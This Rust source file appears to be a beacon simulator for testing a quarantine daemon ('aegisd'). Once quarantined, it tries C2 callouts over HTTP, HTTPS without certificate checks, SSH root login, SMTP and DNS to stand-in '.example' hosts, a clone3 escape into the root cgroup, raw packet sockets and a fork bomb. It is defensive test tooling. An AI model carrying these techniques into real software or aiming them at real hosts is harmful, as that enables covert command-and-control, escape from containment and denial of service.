// SPDX-License-Identifier: MIT OR Apache-2.0
//! The beacon's steps, run in the memfd image `beacon` became, which
//! aegisd quarantines. Nothing runs until the process is in an incident's
//! quarantine scope and a connect to TEST-NET-1 goes through: then aegisd
//! is observing it and every connection lands in the honeypot. The names
//! are under `.example` and the addresses documentation ranges, so even
//! a step that somehow ran unredirected would reach no one.
//!
//! A held process may not write to a file, its stdout included, so the
//! lines are kept and printed once that works again (after a release),
//! or never, if the run ends first.

use std::io::{BufRead, BufReader, Write};
use std::net::{SocketAddr, TcpStream, ToSocketAddrs};
use std::os::fd::AsRawFd;
use std::os::unix::net::UnixStream;
use std::process::{Command, Stdio};
use std::sync::Arc;
use std::time::{Duration, Instant};

/// How long to wait to be quarantined and then observed: an emulated
/// host takes seconds where a real one takes milliseconds.
const WAIT: Duration = Duration::from_secs(90);
/// Each step's own bound.
const IO: Duration = Duration::from_secs(10);
/// The raw TCP step, which is also the probe for an open network.
const RAW: &str = "192.0.2.10:4444";
const C2: &str = "c2.beacon.example";
const SSH: &str = "ssh.beacon.example";
const MAIL: &str = "mail.beacon.example";
const V6: &str = "[2001:db8::10]:80";
const UNIX: &str = "/run/dbus/system_bus_socket";
/// Past this the fork bomb stops by itself, capped or not.
const BOMB_MAX: usize = 4096;
/// Where each fork-bomb child writes its file once it is let go.
const KIDS_DIR: &str = "/run/aegis-beacon-kids";
/// The fork bomb's children, reaped (or killed) once the report is out.
static KIDS: std::sync::Mutex<Vec<i32>> = std::sync::Mutex::new(Vec::new());

type Step = Result<String, String>;

fn err(e: impl std::fmt::Display) -> String {
    e.to_string()
}

pub fn run(stay: u64, old: i32, fork_bomb: bool, linger: u64, tap: Option<&str>) -> i32 {
    let end = Instant::now() + Duration::from_secs(stay);
    let mut out = Vec::new();
    let code = steps(&mut out, old, fork_bomb, linger, tap);
    report(&out, end);
    reap(end);
    std::thread::sleep(end.saturating_duration_since(Instant::now()));
    code
}

fn line(out: &mut Vec<String>, step: &str, target: &str, r: Step) {
    out.push(match r {
        Ok(d) => format!("{step} {target}: ok {d}"),
        Err(e) => format!("{step} {target}: refused {e}"),
    });
}

fn steps(out: &mut Vec<String>, old: i32, fork_bomb: bool, linger: u64, tap: Option<&str>) -> i32 {
    if !in_quarantine() {
        out.push("beacon: never quarantined; no step run".into());
        return 1;
    }
    let r = wait_open();
    let open = r.is_ok();
    line(out, "tcp", RAW, r);
    if !open {
        out.push("beacon: the network never opened; no other step run".into());
        return 1;
    }
    line(out, "dns", C2, resolve(C2, 80).map(|a| a.ip().to_string()));
    line(
        out,
        "http",
        &format!("http://{C2}/beacon"),
        curl(&[&format!("http://{C2}/beacon")]),
    );
    let https = format!("https://{C2}/");
    line(out, "https-noverify", &https, curl(&["-k", &https]));
    line(out, "https-verify", &https, curl(&[&https]));
    line(out, "ssh", &format!("root@{SSH}"), ssh());
    line(out, "smtp", &format!("{MAIL}:587"), smtp());
    line(out, "ipv6", V6, connect(V6));
    line(
        out,
        "unix",
        UNIX,
        UnixStream::connect(UNIX)
            .map(|_| String::new())
            .map_err(err),
    );
    line(out, "old-socket", RAW, old_socket(old));
    line(
        out,
        "clone-into-cgroup",
        "/sys/fs/cgroup",
        clone_into_root(),
    );
    line(out, "fork-write", "/tmp", fork_write());
    // The hold's socket_create and file_open checks, and its write check
    // on an anon inode that isn't an eventfd.
    line(out, "af-packet", "socket", packet_socket());
    line(out, "tun", "/dev/net/tun", open_rw("/dev/net/tun"));
    match tap {
        Some(t) => line(out, "tap", TAP_LINK, renamed_tap(t)),
        None => out.push(format!("tap {TAP_LINK}: skipped (no macvtap device given)")),
    }
    line(out, "anon-write", "[fanotify]", fanotify_write());
    if fork_bomb {
        line(out, "fork-bomb", "pids.max", bomb());
    }
    // A second raw session says, to anyone watching the incident, that
    // every step has run.
    line(out, "done", RAW, send(b"aegis-sim beacon done\n"));
    if linger > 0 {
        line(out, "linger", "192.0.2.10:53", linger_dns(linger));
    }
    0
}

fn last_err() -> String {
    err(std::io::Error::last_os_error())
}

/// An AF_PACKET socket, as one would be handed to vhost-net.
fn packet_socket() -> Step {
    // SAFETY: plain socket(2); the fd is closed at once.
    let fd = unsafe {
        libc::socket(
            libc::AF_PACKET,
            libc::SOCK_RAW,
            i32::from((libc::ETH_P_ALL as u16).to_be()),
        )
    };
    if fd < 0 {
        return Err(last_err());
    }
    unsafe { libc::close(fd) };
    Ok(String::new())
}

/// Where the tap step links the macvtap node: a new name on the same
/// devtmpfs, so only the device number can tell what it is.
const TAP_LINK: &str = "/dev/aegis-beacon-tap";

/// Links the macvtap node `tap` under `TAP_LINK`, as a held root could,
/// and opens that.
fn renamed_tap(tap: &str) -> Step {
    let _ = std::fs::remove_file(TAP_LINK);
    std::fs::hard_link(tap, TAP_LINK).map_err(|e| format!("linking {tap}: {e}"))?;
    let r = open_rw(TAP_LINK);
    let _ = std::fs::remove_file(TAP_LINK);
    r
}

fn open_rw(path: &str) -> Step {
    std::fs::OpenOptions::new()
        .read(true)
        .write(true)
        .open(path)
        .map(|_| String::new())
        .map_err(err)
}

/// A write to a fanotify fd: an anon inode, like an eventfd, but not one.
/// The response is nonsense, so with the write allowed the kernel would
/// still answer EINVAL or ENOENT; the hold answers EPERM first.
fn fanotify_write() -> Step {
    // SAFETY: fanotify_init returns an fd or -1; the write reads 8 bytes
    // from a live buffer; the fd is closed after.
    unsafe {
        let fd = libc::fanotify_init(libc::FAN_CLASS_CONTENT, libc::O_RDWR as u32);
        if fd < 0 {
            return Err(format!("fanotify_init: {}", last_err()));
        }
        let r = libc::write(fd, [0u8; 8].as_ptr().cast(), 8);
        let e = last_err();
        libc::close(fd);
        if r < 0 {
            Err(e)
        } else {
            Ok(format!("wrote {r} bytes"))
        }
    }
}

/// A DNS query to 192.0.2.10:53 once a second for `secs` seconds, each
/// from a new socket: observed, it reaches the honeypot; while nft's
/// DNAT is missing, the egress guard refuses it (EPERM).
fn linger_dns(secs: u64) -> Step {
    // An A query for linger.beacon.example.
    let q: &[u8] = b"\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06linger\x06beacon\x07example\x00\x00\x01\x00\x01";
    let (mut sent, mut refused, mut failed) = (0, 0, 0);
    for _ in 0..secs {
        let r = std::net::UdpSocket::bind("0.0.0.0:0").and_then(|s| s.send_to(q, "192.0.2.10:53"));
        match r {
            Ok(_) => sent += 1,
            Err(e) if e.raw_os_error() == Some(libc::EPERM) => refused += 1,
            Err(_) => failed += 1,
        }
        std::thread::sleep(Duration::from_secs(1));
    }
    Ok(format!("{sent} sent, {refused} refused, {failed} failed"))
}

/// Whether this process is, or within `WAIT` gets, in an incident's
/// quarantine scope or its box.
fn in_quarantine() -> bool {
    let until = Instant::now() + WAIT;
    loop {
        let cg = std::fs::read_to_string("/proc/self/cgroup").unwrap_or_default();
        if in_incident_scope(&cg, root_fs()) {
            return true;
        }
        if Instant::now() >= until {
            return false;
        }
        std::thread::sleep(Duration::from_millis(250));
    }
}

/// `statfs(2)`'s `f_type` for overlayfs.
pub const OVERLAYFS_MAGIC: i64 = 0x794c_7630;

/// Whether this process is in an incident's quarantine scope, from its
/// `/proc/self/cgroup` text and its root's `f_type`. In a box the cgroup
/// namespace's root is the `-b` scope, so the path reads `/`, and the
/// root is the box's overlay. A container with its own cgroup namespace
/// and an overlay root reads the same, so this is no proof outside an
/// e2e host.
pub fn in_incident_scope(cgroup: &str, root_fs: i64) -> bool {
    cgroup.lines().any(|l| {
        (l.contains("/aegis-quarantine.slice/aegis-incident-") && l.ends_with("-q.scope"))
            || (l == "0::/" && root_fs == OVERLAYFS_MAGIC)
    })
}

/// The `f_type` of `/`, 0 if it can't be read.
pub fn root_fs() -> i64 {
    // SAFETY: statfs fills a struct we own, through a NUL-terminated path.
    unsafe {
        let mut st: libc::statfs = std::mem::zeroed();
        if libc::statfs(c"/".as_ptr(), &mut st) == 0 {
            st.f_type as i64
        } else {
            0
        }
    }
}

/// The raw TCP step, retried while the hold still refuses it: aegisd
/// opens the network a moment after the move.
fn wait_open() -> Step {
    let until = Instant::now() + WAIT;
    loop {
        match raw(b"aegis-sim beacon\n") {
            Err(e) if e.raw_os_error() == Some(libc::EPERM) && Instant::now() < until => {
                std::thread::sleep(Duration::from_millis(250));
            }
            r => return r.map_err(err),
        }
    }
}

fn send(msg: &[u8]) -> Step {
    raw(msg).map_err(err)
}

/// `msg` to the raw TCP port.
fn raw(msg: &[u8]) -> std::io::Result<String> {
    let mut s = TcpStream::connect_timeout(&RAW.parse().unwrap(), IO)?;
    s.write_all(msg)?;
    Ok(format!("sent {} bytes", msg.len()))
}

/// `name`'s first IPv4 address, through getaddrinfo as most clients ask.
fn resolve(name: &str, port: u16) -> Result<SocketAddr, String> {
    (name, port)
        .to_socket_addrs()
        .map_err(err)?
        .find(SocketAddr::is_ipv4)
        .ok_or_else(|| "no IPv4 address".into())
}

/// curl, as a payload would shell out to it. The response can't be
/// written out under the hold, so "had the response" is exit 0 or 23
/// (a local write failed).
fn curl(args: &[&str]) -> Step {
    let st = Command::new("/usr/bin/curl")
        .args(["-sS", "-m", "10", "-o", "/dev/null"])
        .args(args)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .map_err(err)?;
    match st.code() {
        Some(c @ (0 | 23)) => Ok(format!("(curl exit {c})")),
        c => Err(format!(
            "(curl exit {})",
            c.map_or("signal".into(), |c| c.to_string())
        )),
    }
}

fn connect(to: &str) -> Step {
    let to: SocketAddr = to.parse().unwrap();
    TcpStream::connect_timeout(&to, IO)
        .map(|_| String::new())
        .map_err(err)
}

struct Trusting;

impl russh::client::Handler for Trusting {
    type Error = russh::Error;

    async fn check_server_key(
        &mut self,
        _: &russh::keys::PublicKeyOrCertificate,
    ) -> Result<bool, Self::Error> {
        Ok(true)
    }
}

/// A password login as root, then `uname -a`; its first line back.
fn ssh() -> Step {
    let to = resolve(SSH, 22)?;
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .map_err(err)?;
    rt.block_on(async {
        tokio::time::timeout(2 * IO, async {
            use russh::client;
            let s = tokio::net::TcpStream::connect(to).await.map_err(err)?;
            let cfg = Arc::new(client::Config::default());
            let mut h = client::connect_stream(cfg, s, Trusting)
                .await
                .map_err(err)?;
            if !h
                .authenticate_password("root", "beacon")
                .await
                .map_err(err)?
                .success()
            {
                return Err("password refused".into());
            }
            let mut ch = h.channel_open_session().await.map_err(err)?;
            ch.exec(true, "uname -a").await.map_err(err)?;
            let mut got = Vec::new();
            while let Some(m) = ch.wait().await {
                if let russh::ChannelMsg::Data { data } = m {
                    got.extend_from_slice(&data);
                }
            }
            let _ = h.disconnect(russh::Disconnect::ByApplication, "", "").await;
            let got = String::from_utf8_lossy(&got);
            Ok(got.lines().next().unwrap_or("").to_string())
        })
        .await
        .map_err(|_| "timed out".to_string())?
    })
}

/// A message sent with AUTH PLAIN (beacon / beacon), no STARTTLS.
fn smtp() -> Step {
    let s = TcpStream::connect_timeout(&resolve(MAIL, 587)?, IO).map_err(err)?;
    s.set_read_timeout(Some(IO)).map_err(err)?;
    let mut w = s.try_clone().map_err(err)?;
    let mut r = BufReader::new(s);
    let mut said = String::new();
    // The last line of each reply ("250 x", not "250-x") carries its code.
    let mut reply = |want: &str| -> Result<(), String> {
        loop {
            said.clear();
            if r.read_line(&mut said).map_err(err)? == 0 {
                return Err("connection closed".into());
            }
            if said.as_bytes().get(3) != Some(&b'-') {
                break;
            }
        }
        if said.starts_with(want) {
            Ok(())
        } else {
            Err(format!("wanted {want}, got {}", said.trim_end()))
        }
    };
    reply("220")?;
    for (send, want) in [
        ("EHLO beacon.example", "250"),
        ("AUTH PLAIN AGJlYWNvbgBiZWFjb24=", "235"),
        ("MAIL FROM:<beacon@beacon.example>", "250"),
        ("RCPT TO:<c2@beacon.example>", "250"),
        ("DATA", "354"),
        ("Subject: beacon\r\n\r\nhello from aegis-sim\r\n.", "250"),
        ("QUIT", "221"),
    ] {
        w.write_all(format!("{send}\r\n").as_bytes()).map_err(err)?;
        reply(want)?;
    }
    Ok("authenticated and sent".into())
}

/// A connect on the socket made before the quarantine.
fn old_socket(fd: i32) -> Step {
    // SAFETY: sockaddr_in is plain data; connect reads only its length.
    let r = unsafe {
        let mut sa: libc::sockaddr_in = std::mem::zeroed();
        sa.sin_family = libc::AF_INET as libc::sa_family_t;
        sa.sin_port = 4444u16.to_be();
        sa.sin_addr.s_addr = u32::from_be_bytes([192, 0, 2, 10]).to_be();
        libc::connect(
            fd,
            (&raw const sa).cast(),
            std::mem::size_of::<libc::sockaddr_in>() as libc::socklen_t,
        )
    };
    if r == 0 {
        Ok(String::new())
    } else {
        Err(err(std::io::Error::last_os_error()))
    }
}

/// clone3 with CLONE_INTO_CGROUP into the root cgroup.
fn clone_into_root() -> Step {
    const CLONE_INTO_CGROUP: u64 = 0x2_0000_0000;
    let root = std::fs::File::open("/sys/fs/cgroup").map_err(err)?;
    // struct clone_args: flags, pidfd, child_tid, parent_tid,
    // exit_signal, stack, stack_size, tls, set_tid, set_tid_size, cgroup.
    let mut args = [0u64; 11];
    args[0] = CLONE_INTO_CGROUP;
    args[4] = libc::SIGCHLD as u64;
    args[10] = root.as_raw_fd() as u64;
    // SAFETY: like fork(2): no CLONE_VM, so the child has its own copy
    // of memory and only calls _exit.
    let pid = unsafe { libc::syscall(libc::SYS_clone3, args.as_mut_ptr(), size_of_val(&args)) };
    match pid {
        0 => unsafe { libc::_exit(0) },
        p if p > 0 => {
            // SAFETY: reaping the child just made.
            unsafe { libc::waitpid(p as i32, std::ptr::null_mut(), 0) };
            Ok(format!("child {p} started in the root cgroup"))
        }
        _ => Err(err(std::io::Error::last_os_error())),
    }
}

/// A child forks off and writes a new file. Its exit says how that went:
/// 0 refused with EPERM, 1 written, 2 anything else.
fn fork_write() -> Step {
    let path = format!("/tmp/aegis-beacon-fork.{}\0", std::process::id());
    // SAFETY: fork from a single-threaded process; the child makes only
    // async-signal-safe calls before _exit.
    match unsafe { libc::fork() } {
        0 => unsafe {
            let p = path.as_ptr().cast();
            let fd = libc::open(p, libc::O_CREAT | libc::O_EXCL | libc::O_WRONLY, 0o600);
            if fd < 0 {
                libc::_exit(2);
            }
            let n = libc::write(fd, b"x".as_ptr().cast(), 1);
            let eperm = n < 0 && *libc::__errno_location() == libc::EPERM;
            libc::unlink(p);
            libc::_exit(if n == 1 {
                1
            } else if eperm {
                0
            } else {
                2
            });
        },
        p if p > 0 => {
            let mut st = 0;
            // SAFETY: reaping the child just forked.
            unsafe { libc::waitpid(p, &mut st, 0) };
            match libc::WIFEXITED(st).then(|| libc::WEXITSTATUS(st)) {
                Some(0) => Err(format!("child {p}: write: Operation not permitted")),
                Some(1) => Ok(format!("child {p} wrote it")),
                _ => Err(format!("child {p}: status {st}, not the hold")),
            }
        }
        _ => Err(err(std::io::Error::last_os_error())),
    }
}

/// Forks children until fork fails. Each child is held from before it
/// runs (the kernel copies the hold), so each tries once a second to
/// write its own file under `KIDS_DIR` and exits once a release lets it:
/// a file per child says the release unheld every one. "refused" with
/// the count and errno when it is capped.
fn bomb() -> Step {
    let mut kids = Vec::new();
    let mut why = None;
    while kids.len() < BOMB_MAX {
        let path = std::ffi::CString::new(format!("{KIDS_DIR}/{}", kids.len())).unwrap();
        // SAFETY: as in fork_write; the child makes only async-signal-safe
        // calls, with a path made before the fork.
        match unsafe { libc::fork() } {
            0 => loop {
                unsafe {
                    let fd = libc::open(path.as_ptr(), libc::O_CREAT | libc::O_WRONLY, 0o644);
                    if fd >= 0 && libc::write(fd, b"x".as_ptr().cast(), 1) == 1 {
                        libc::_exit(0);
                    }
                    if fd >= 0 {
                        libc::close(fd);
                    }
                    libc::sleep(1);
                }
            },
            p if p > 0 => kids.push(p),
            _ => {
                why = Some(std::io::Error::last_os_error());
                break;
            }
        }
    }
    let n = kids.len();
    *KIDS.lock().unwrap() = kids;
    match why {
        Some(e) => Err(format!("after {n} children: {e}")),
        None => Ok(format!("{n} children, never capped")),
    }
}

/// Reaps the fork bomb's children as they exit, until `end`; kills any
/// still there then.
fn reap(end: Instant) {
    let mut kids = std::mem::take(&mut *KIDS.lock().unwrap());
    while !kids.is_empty() && Instant::now() < end {
        // SAFETY: polling our own children.
        kids.retain(|&p| unsafe { libc::waitpid(p, std::ptr::null_mut(), libc::WNOHANG) } == 0);
        std::thread::sleep(Duration::from_millis(200));
    }
    for p in kids {
        // SAFETY: signalling and reaping our own children.
        unsafe {
            libc::kill(p, libc::SIGKILL);
            libc::waitpid(p, std::ptr::null_mut(), 0);
        }
    }
}

#[cfg(test)]
#[test]
fn a_box_counts_as_quarantine() {
    let q = "0::/aegis.slice/aegis-quarantine.slice/aegis-incident-AEG-1-q.scope\n";
    assert!(in_incident_scope(q, XFS_MAGIC));
    // Boxed: the cgroup namespace's root is the -b scope, and / an overlay.
    assert!(in_incident_scope("0::/\n", OVERLAYFS_MAGIC));
    assert!(!in_incident_scope("0::/\n", XFS_MAGIC));
    assert!(!in_incident_scope(
        "0::/user.slice/session-3.scope\n",
        OVERLAYFS_MAGIC
    ));
    assert!(!in_incident_scope(
        "0::/aegis.slice/aegis-throttle.slice/aegis-incident-AEG-1.scope\n",
        XFS_MAGIC
    ));
}

#[cfg(test)]
const XFS_MAGIC: i64 = 0x5846_5342;

/// Writes `lines` to stdout, retrying while the hold refuses it, until
/// `end`.
fn report(lines: &[String], end: Instant) {
    let text = lines.iter().map(|l| format!("{l}\n")).collect::<String>();
    let mut b = text.as_bytes();
    while !b.is_empty() {
        // SAFETY: writes from a live buffer of the length given.
        let n = unsafe { libc::write(1, b.as_ptr().cast(), b.len()) };
        if n > 0 {
            b = &b[n as usize..];
        } else if Instant::now() >= end {
            return;
        } else {
            std::thread::sleep(Duration::from_secs(1));
        }
    }
}
